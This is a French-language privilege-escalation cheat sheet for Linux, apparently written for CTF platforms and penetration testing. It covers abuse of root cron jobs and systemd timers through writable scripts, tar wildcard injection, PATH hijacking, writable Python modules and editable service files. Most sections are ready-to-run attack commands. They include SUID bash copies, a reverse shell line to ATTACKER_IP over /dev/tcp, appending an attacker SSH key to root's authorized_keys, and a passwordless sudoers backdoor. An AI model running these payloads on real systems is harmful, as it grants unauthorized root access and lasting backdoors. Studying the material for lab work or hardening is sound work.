# Cron Jobs / Scheduled Tasks — Linux PrivEsc

> Les tâches planifiées s'exécutent souvent en `root`. Si tu peux influencer ce qui est exécuté (script writable, wildcard, PATH, dépendance), tu obtiens l'exécution de code en tant que root.

## 1. Énumération

```bash
# Cron
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/
crontab -l
ls -la /var/spool/cron/crontabs/ 2>/dev/null
ls -la /var/spool/cron/ 2>/dev/null

# Systemd timers (équivalent moderne)
systemctl list-timers --all 2>/dev/null
systemctl cat <service>.service 2>/dev/null

# Fichiers exécutés par root récemment modifiés / scripts custom
find /opt /usr/local/bin /usr/local/sbin /srv /var/scripts -type f 2>/dev/null
grep -RIn "#!/bin" /opt /srv /usr/local/bin 2>/dev/null | head
```

### Outil clé : pspy
`pspy` montre les processus lancés en temps réel (y compris ceux déclenchés par cron) **sans privilèges root**. Indispensable quand la tâche n'apparaît pas dans `/etc/crontab`.

```bash
# Transférer pspy64 puis:
chmod +x pspy64
./pspy64
# Observer les commandes qui reviennent chaque minute / 5 min
```

Fallback manuel (bruyant, moins précis) :
```bash
# snapshot process diff
prev=$(mktemp); ps -eo user,args --no-headers | sort -u > "$prev"
while true; do
  cur=$(mktemp); ps -eo user,args --no-headers | sort -u > "$cur"
  diff "$prev" "$cur" | grep '^>' 
  mv "$cur" "$prev"; sleep 1
done
```

## 2. Schéma

```
Tâche root planifiée (cron/systemd timer)
        │
        ├─ script appelé est writable ──────────────> injecter payload
        ├─ dossier du script writable ──────────────> remplacer le script
        ├─ wildcard dans la commande (*, tar) ──────> injection d'options
        ├─ commande appelée sans chemin absolu ─────> PATH hijack
        ├─ dépendance/import/module writable ───────> hijack lib
        └─ binaire appelé est remplaçable ──────────> remplacer
```

## 3. Comprendre une ligne crontab

```
* * * * * root /opt/backup.sh
│ │ │ │ │  │    └─ commande
│ │ │ │ │  └────── utilisateur
│ │ │ │ └──────── jour de semaine (0-7)
│ │ │ └────────── mois
│ │ └──────────── jour du mois
│ └────────────── heure
└──────────────── minute

*/5 * * * *   = toutes les 5 minutes
0  * * * *    = toutes les heures
@reboot       = au démarrage
```

## 4. Cas A — Script cron writable

### Exemple réel (pattern THM Linux PrivEsc / PG / HTB)
```bash
$ cat /etc/crontab
* * * * * root /opt/cleanup.sh

$ ls -la /opt/cleanup.sh
-rwxrwxrwx 1 root root 55 May 10 12:00 /opt/cleanup.sh
```

Exploitation :
```bash
# Payload 1: SUID bash (propre, stable)
cat >> /opt/cleanup.sh << 'SH'
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH

# Attendre 1 minute
ls -la /tmp/rootbash
/tmp/rootbash -p
```

Autres payloads :
```bash
# Reverse shell
echo 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' > /opt/cleanup.sh

# Ajouter clé SSH root
echo 'mkdir -p /root/.ssh && echo "ssh-ed25519 AAAA... attacker" >> /root/.ssh/authorized_keys' > /opt/cleanup.sh

# Ajouter user sudo
echo 'echo "user ALL=(ALL) NOPASSWD:ALL" > /etc/sudoers.d/user' > /opt/cleanup.sh
```

> Choisir un payload qui laisse une preuve stable. Le SUID bash est pratique en CTF.

## 5. Cas B — Wildcard injection (tar)

### Exemple réel (classique)
Crontab :
```bash
* * * * * root cd /var/backups && tar -zcf /tmp/backup.tar.gz *
```

Le `*` est expansé par le shell. Des noms de fichiers peuvent devenir des options `tar`.

Exploitation :
```bash
cd /var/backups
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\n' > shell.sh
chmod +x shell.sh
# Noms de fichiers interprétés comme options tar
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
# Attendre l'exécution du cron
```

Après déclenchement :
```bash
/tmp/rootbash -p
```

### Autres commandes sensibles aux wildcards
- `chown root:root *` / `chmod` (abus via `--reference`)
- `rsync -a * ...` (`-e` peut mener à RCE)
- `zip` / `7z` selon options

Référence : GTFOArgs / HackTricks wildcard injection.

## 6. Cas C — PATH hijack dans cron

### Exemple
```bash
$ cat /etc/crontab
SHELL=/bin/sh
PATH=/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

* * * * * root backup.sh
```

`backup.sh` est appelé sans chemin absolu et `/home/user` est en premier dans le PATH.

Exploitation :
```bash
cat > /home/user/backup.sh << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
chmod +x /home/user/backup.sh
```

> Vérifier aussi le `PATH` défini dans le script lui-même.

## 7. Cas D — Dépendance / import writable

Script root :
```bash
#!/usr/bin/env python3
import backup_lib
backup_lib.run()
```

Si `backup_lib.py` est dans un emplacement writable (ou si le script s'exécute depuis un dossier writable où un module peut être planté) :
```bash
# Trouver le module
find / -name "backup_lib.py" 2>/dev/null
ls -la /opt/scripts/backup_lib.py
# Si writable, injecter
echo 'import os; os.system("cp /bin/bash /tmp/rb && chmod +s /tmp/rb")' >> /opt/scripts/backup_lib.py
```

Même logique pour : scripts bash qui `source` un fichier writable, Node/PHP includes, etc.

## 8. Cas E — Systemd timers / services

```bash
systemctl list-timers --all
# Trouver le service lié
systemctl cat backup.service
ls -la /etc/systemd/system/backup.service
ls -la /lib/systemd/system/backup.service
```

Exemple :
```ini
[Service]
Type=oneshot
ExecStart=/opt/backup.sh
```

Si `/opt/backup.sh` est writable -> comme Cas A.  
Si le fichier `.service` est writable -> modifier `ExecStart=` :
```ini
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash'
```
Puis (si tu peux) `systemctl daemon-reload` / `systemctl start backup.service`, sinon attendre le timer.

## 9. Cas réel / plateformes

- **THM Linux PrivEsc** : cron PATH, cron wildcards, cron script overwrite (exercices canoniques).
- **HTB Bashed** (proche) : script/web context menant à exécution; sur d'autres HTB, cron script writable est récurrent.
- **PG Practice** : nombreuses boxes avec cron root appelant script dans `/opt` writable ou wildcard tar.
- **Pentest réel** : scripts de backup en root avec permissions lâches, dépôts git pullés puis exécutés.

## 10. Erreurs fréquentes

- Ne regarder que `/etc/crontab` et rater `cron.d`, timers systemd, scripts invoqués.
- Oublier `pspy` quand rien n'est visible statiquement.
- Modifier un script sans garder sa fonctionnalité (parfois ça casse un service visible).
- Oublier le caractère exécutable / shebang.

## 11. Checklist

```text
[ ] cat /etc/crontab + ls cron.d/cron.*
[ ] systemctl list-timers --all
[ ] Lancer pspy64 (observer 2-5 min)
[ ] Pour chaque tâche root: script cible writable ?
[ ] Dossier parent writable ?
[ ] Wildcard dans la commande ?
[ ] Chemin relatif / PATH contrôlable ?
[ ] Imports/dépendances writables ?
[ ] Payload prêt (SUID bash / reverse shell)
```

## Références
- https://github.com/DominicBreuker/pspy
- https://gtfobins.github.io/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#scheduled-cron-jobs
